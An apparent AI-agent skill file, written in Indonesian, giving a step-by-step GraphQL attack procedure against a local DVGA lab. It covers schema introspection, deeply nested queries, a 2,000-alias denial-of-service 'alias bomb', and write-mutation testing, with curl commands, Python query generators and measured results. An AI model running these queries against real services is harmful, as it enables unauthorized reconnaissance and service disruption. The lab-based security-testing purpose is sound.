---
name: hx-graphql-introspection
description: 'Use when GraphQL: kedalaman, alias bomb, introspection.'
version: 1.1.0
author: kurasi-hermes
license: MIT
category: security
tags: ["graphql", "introspection", "alias-bomb", "depth-limit", "dos"]
triggers: ["graphql introspection schema", "query bertingkat dalam", "alias bomb graphql", "depth limit test"]
dependencies: ["docker", "curl", "python3", "jq"]
metadata:
  hermes:
    category: security
    tags: [graphql, introspection, alias-bomb, depth-limit, dos]
    related_skills: [hx-poc-idor-bola, hx-webapp-uji-playwright]
---

# GraphQL — pemetaan skema lewat introspection + query bertingkat

Endpoint GraphQL tanpa pengerasan akan mengembalikan **skema internalnya sendiri** saat dikirim
`{__schema{types{name}}}`: seluruh tipe, field, argumen, dan mutasi — termasuk field yang tidak pernah
dipakai UI. Peta skema itu lalu dipakai untuk menyusun query sah, dan relasi dua arah antar-tipe
(`Paste.owner` → `Owner.pastes`) membuat satu request bisa melebar secara eksponensial lewat
**kedalaman bersarang** atau **alias bomb** di level operasi.

Lingkungan: Docker lokal (DVGA `nprashiyer/dvga`, port `:8891`), tanpa dana, tanpa kredensial.
Bukti sah: nama tipe **nyata** dari server (bukan tebakan), query valid yang mengembalikan **baris data**,
dan satu query kedalaman tinggi yang **berperilaku beda** (ukuran/waktu naik, atau error batas kedalaman).

## When to use

- Ada jalur `POST /graphql`, `/api/graphql`, `/graphiql`, `/playground`, `/altair`, atau `?query=` yang
  membalas JSON `{"data"|"errors"}` — bukan HTML SPA.
- Ingin memetakan permukaan serang (field tersembunyi, mutasi `Create*/Delete*/Import*`, argumen debug
  seperti `systemDiagnostics(cmd:)`) sebelum menembak.
- Perlu membuktikan biaya query: kedalaman bersarang 8-10 level, alias ratusan-ribuan, atau fragment
  berulang pada satu operasi.
- Endpoint diklaim "GraphQL" tapi `__schema` dimatikan → pakai jalur fallback di `references/payload-graphql.md`.

Bukan untuk: REST biasa, atau endpoint yang sudah punya depth limit + query allowlist (masih bisa dipetakan,
tapi klaim DoS harus disertai angka batasnya).

## Prasyarat

- Docker + lab `gql-lab` di `~/.hermes/labs/gql-lab` (lihat `references/lab-dvga.md`), port `:8891`.
- `curl`, `python3` (generator query + pengukur waktu), `jq` opsional.
- `Content-Type: application/json`; body selalu `{"query":"..."}` — **POST**, jangan GET.

## Prosedur

1. Konfirmasi endpoint hidup dan bukan HTML SPA: kirim query kosong, cek `content-type` + bentuk galat.
```bash
docker run -d --rm --name gql-lab -p 8891:5013 nprashiyer/dvga:latest
sleep 7
curl -s -m 10 -o /dev/null -w '%{http_code} %{content_type}\n' \
  -X POST -H 'Content-Type: application/json' -d '{"query":"{__typename}"}' \
  http://127.0.0.1:8891/graphql   # harus application/json, bukan text/html
```
2. Introspection minimal — satu request, simpan utuh ke berkas (ini bukti utama):
```bash
mkdir -p ev && printf '%s' '{"query":"{__schema{types{name}}}"}' > ev/introspect.json
curl -s -m 20 -X POST -H 'Content-Type: application/json' --data-binary @ev/introspect.json \
  http://127.0.0.1:8891/graphql -o ev/introspect.out -w 'HTTP %{http_code} %{size_download}B\n'
python3 -c "import json;d=json.load(open('ev/introspect.out'));print([t['name'] for t in d['data']['__schema']['types']])"
```
3. Perluas ke field + argumen per tipe objek, bukan cuma nama tipe (pola: `__type(name:"X")`):
```bash
printf '%s' '{"query":"{__type(name:\"PasteObject\"){fields{name args{name} type{name kind ofType{name}}}}}"}' > ev/t.json
curl -s -m 15 -X POST -H 'Content-Type: application/json' --data-binary @ev/t.json \
  http://127.0.0.1:8891/graphql | jq -c '.data.__type.fields[].name'
```
4. Ambil data sah dari field hasil langkah 3 — inilah baseline ukuran/waktu (di lab: `pastes(public:true){id title owner{name}}`):
```bash
printf '%s' '{"query":"{pastes(public:true){id title owner{name}}}"}' > ev/valid.json
curl -s -m 20 -X POST -H 'Content-Type: application/json' --data-binary @ev/valid.json \
  http://127.0.0.1:8891/graphql -o ev/valid.out -w 'HTTP %{http_code} %{size_download}B %{time_total}s\n'
head -c 200 ev/valid.out
```
5. Cari **siklus relasi** dari langkah 3 (`PasteObject.owner` → `OwnerObject.pastes`). Bangun query bersarang
   dengan generator, jangan ketik manual — kurung kurawal harus seimbang (tiap level membuka 2 blok):
```bash
python3 - <<'EOF'
import json
d=10
q="{pastes(public:true){id title owner{name"
for _ in range(d-1): q+=" pastes{id title owner{name"
q+="}"*(2*d+1)
open("ev/depth10.json","w").write(json.dumps({"query":q}))
print(len(q), q.count("{"), q.count("}"))
EOF
```
6. Ukur baseline vs kedalaman 2/10/20/30 dan catat **batas kedalaman** (apakah ada error `max depth`):
```bash
for f in depth2 depth10; do printf '%s' "{\"query\":\"$(cat ev/$f.txt)\"}" > /dev/null; done
curl -s -m 60 -X POST -H 'Content-Type: application/json' --data-binary @ev/depth10.json \
  http://127.0.0.1:8891/graphql -o ev/depth10.out -w 'depth10 HTTP %{http_code} %{size_download}B %{time_total}s\n'
```
7. Alias bomb: field sama diulang N kali dengan label berbeda — server mengerjakan N resolve, klien dapat N salinan:
```bash
python3 -c "import json;open('ev/alias2000.json','w').write(json.dumps({'query':'{'+' '.join(f'a{i}:pastes(public:true){{id title}}' for i in range(2000))+'}'))"
curl -s -m 120 -X POST -H 'Content-Type: application/json' --data-binary @ev/alias2000.json \
  http://127.0.0.1:8891/graphql -o ev/alias2000.out -w 'alias2000 HTTP %{http_code} %{size_download}B %{time_total}s\n'
```
8. Catat matriks batas: kedalaman tertinggi yang masih 200, jumlah alias tempat waktu melompat, dan
   timeout klien yang dipakai (`-m`). Hentikan penaikan saat server mulai >30 s atau balas 5xx.
9. Mutasi bernilai: uji field `Mutations` hasil langkah 3 untuk tulis data (di lab: `CreatePaste`) — bukti
   dampak integritas, bukan cuma baca.
10. Bersihkan: `docker rm -f gql-lab`.

## Kriteria bukti

- `__schema.types` memuat tipe domain nyata (`PasteObject`, `OwnerObject`, `Mutations`) — bukan hanya
  `String/Int/Boolean`.
- Query valid mengembalikan **baris data** (judul/owner), status `200`, tanpa `errors`.
- Query kedalaman 10 menghasilkan byte/jumlah simpul jauh di atas baseline (lab: 7 731 B vs 1 475 B) atau
  ditolak dengan pesan batas kedalaman yang eksplisit.
- Alias bomb menunjukkan pertumbuhan waktu nyata (lab: 2 000 alias → 15,99 s, 844 900 B) — bukan sekadar
  "request diterima".
- Kontrol negatif: field salah (`titleX`) → `400` + `Did you mean "title"?`, membuktikan angka di atas
  berasal dari skema, bukan refleksi buta.

## Jebakan

- **`bkimminich/juice-shop:latest` tidak punya `/graphql`.** v20.5.0 tidak memuat rute GraphQL sama sekali:
  `POST /graphql` membalas **HTML** `index.html` (200, 9 984 B) dan `build/routes/` tidak berisi `graphql.js`.
  Jangan simpulkan "endpoint mati" — pakai lab DVGA.
- `GET /graphql?query=...` sering dilayani SPA; selalu POST JSON.
- Argumen hanya berlaku di field pemiliknya: `pastes(public:true)` sah di `Query`, tetapi **tidak** di
  `OwnerObject.pastes` → `Unknown argument "public" on field "pastes" of type "OwnerObject"`.
- Generator kurung kurawal gampang kurang satu → `Syntax Error ... Expected Name, found EOF`. Hitung
  `q.count("{") == q.count("}")` sebelum kirim.
- Kutip ganda di dalam JSON body: pakai `printf '%s'` + `--data-binary @file`, jangan `-d "..."`
  berlapis escape.
- DVGA **tidak punya depth limit**: 30 level tetap `200` (0,20 s). Klaim "terlalu dalam" harus disertai
  angka; yang benar-benar menusuk adalah alias bomb dan kombinasi kedalaman × alias.
- Alias >2 000 di image ini mulai menusuk (>16 s); karena debug server Flask single-worker, request
  berikutnya ikut tertahan — pasang `-m` agar tidak menggantung.
- `data` boleh ada bersama `errors` (partial success); periksa keduanya, jangan hanya status.
- Lab tanpa rate limit. Di target nyata kirim bertahap (~1 req/dtk) dan hormati `429`/`Retry-After`;
  introspection penuh + alias 2 000 sekaligus bisa memicu blokir WAF, bukan temuan DoS.
- Introspection bisa dimatikan (`introspection: false`) → `__schema` balas error; fallback tebak-field
  ada di `references/payload-graphql.md`.
- GraphQL security: depth limiting, breadth/batch limiting, dan query complexity analysis adalah kontrol terpisah; `__typename` wajib di spec, `__schema`/`__type` yang membuka peta.

## Verifikasi

- Ulangi langkah 2 dua kali: daftar tipe harus identik dan tetap memuat `PasteObject`.
- Kontrol negatif langkah 1/8: `{pastes{titleX}}` → `400`, pesan menyebut `title`; query benar → `200` + data.
- Angka baseline vs kedalaman vs alias harus dari berkas `.out` yang sama sesi, bukan dari ingatan.
- Batas kedalaman dilaporkan apa adanya: kalau 30 level masih 200, tulis "tanpa batas", jangan karang limit.
- Bandingkan `size_download` dengan `wc -c ev/*.out` — harus sama, membuktikan tidak ada pemotongan `head`.

## Rujukan

- `references/lab-dvga.md` — lab lengkap, kredensial contoh, pembersihan, dan pengecekan versi image.
- `references/payload-graphql.md` — template introspection, generator kedalaman/alias, fallback tanpa
  introspection, dan matriks batas.
- `references/dorks.md` — pencarian endpoint GraphQL (≤25 baris).
- `references/evidence/` — tangkapan mentah yang sama dengan `verification.md` (`introspect.out`, `valid.out`,
  `depth2.out`, `depth10.out`, `depth10.json`).
- `verification.md` — keluaran mentah sesi lab.
- `provenance.md` — sumber, SHA-256, lisensi, dan bagian yang diubah.

## Sumber diperiksa

- `https://graphql.org/learn/introspection` — introspection `__schema`/`__type`; `__typename` disediakan spesifikasi (dibuka 2026-12-21).
- `https://graphql.org/learn/security` — kontrol keamanan: depth limiting, breadth/batch limiting, query complexity, trusted documents (dibuka 2026-12-21).
